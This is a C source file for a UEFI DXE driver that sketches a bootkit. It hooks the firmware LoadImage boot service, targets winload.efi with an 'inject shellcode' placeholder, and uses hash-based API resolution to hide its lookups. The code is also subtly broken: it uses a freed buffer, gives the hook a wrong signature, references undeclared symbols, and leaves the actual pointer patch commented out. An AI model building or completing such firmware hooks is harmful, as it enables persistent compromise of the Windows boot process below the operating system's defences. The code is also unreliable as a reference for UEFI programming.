#include <Uefi.h>
#include <Protocol/LoadedImage.h>
#include <Library/UefiBootServicesTableLib.h>
#include <Library/UefiLib.h>
#include <Library/MemoryAllocationLib.h>
#include <Library/BaseLib.h>

// Original LoadImage pointer
EFI_LOAD_IMAGE LoadImageOriginal;

// Hash-based API resolution (djb2 example)
UINT32 HashString (IN CHAR8 *String) {
  UINT32 Hash = 5381;
  INTN Index;
  for (Index = 0; String[Index] != 0; Index++) {
    Hash = ((Hash << 5) + Hash) + String[Index];
  }
  return Hash;
}

// Custom hooked LoadImage
EFI_STATUS
EFIAPI
HookedLoadImage (
  IN EFI_BOOT_SERVICES  *BootServices,
  IN EFI_HANDLE         ParentImageHandle,
  IN EFI_DEVICE_PATH_PROTOCOL  *FilePath,
  IN VOID               *SourceBuffer OPTIONAL,
  IN UINTN              SourceSize,
  IN BOOLEAN            BootPolicy,
  OUT EFI_HANDLE        *ImageHandle
  )
{
  // Pre-hook: Log or check path (e.g., block/patch winload.efi)
  if (FilePath != NULL) {
    CHAR8 *PathStr = ConvertDevicePathToText(FilePath, TRUE, TRUE);
    DEBUG ((DEBUG_INFO, "HookedLoadImage: Loading %a\n", PathStr));
    FreePool(PathStr);
    
    // Example: Patch if targeting specific module
    if (AsciiStrStr(PathStr, "winload.efi") != NULL) {
      // Inject shellcode here (see #4)
    }
  }
  
  // Call original
  return LoadImageOriginal (BootServices, ParentImageHandle, FilePath, SourceBuffer,
                            SourceSize, BootPolicy, ImageHandle);
}

// Hook installation in entry point
EFI_STATUS
EFIAPI
HookDxeEntryPoint (
  IN EFI_HANDLE        ImageHandle,
  IN EFI_SYSTEM_TABLE  *SystemTable
  )
{
  EFI_STATUS Status;
  
  // Resolve original LoadImage via hashing or LocateProtocol
  UINT32 LoadImageHash = HashString("LoadImage");
  // In full impl: Traverse BootServices table to find matching hash
  
  // For simplicity, assume direct access (in real: copy from gBS)
  LoadImageOriginal = gBS->LoadImage;
  
  // Hook: Overwrite function pointer (requires mem patch or protocol replacement)
  // Safer: Install replacement Boot Services table via custom protocol
  Status = gBS->CreateEvent (EVT_NOTIFY_SIGNAL, TPL_CALLBACK,
                             (EFI_EVENT_NOTIFY) InstallHook, NULL, &gHookEvent);
  if (!EFI_ERROR(Status)) {
    Status = gBS->SetTimer (gHookEvent, TimerPeriodic, 10000000);  // Poll for DXE ready
  }
  
  return EFI_SUCCESS;
}

VOID
EFIAPI
InstallHook (
  IN EFI_EVENT Event,
  IN VOID *Context
  )
{
  // Patch gBS->LoadImage pointer atomically (use InterlockedExchangePointer in full)
  // InterlockedExchangePointer(&gBS->LoadImage, HookedLoadImage);
  
  DEBUG ((DEBUG_INFO, "Boot service hook installed!\n"));
}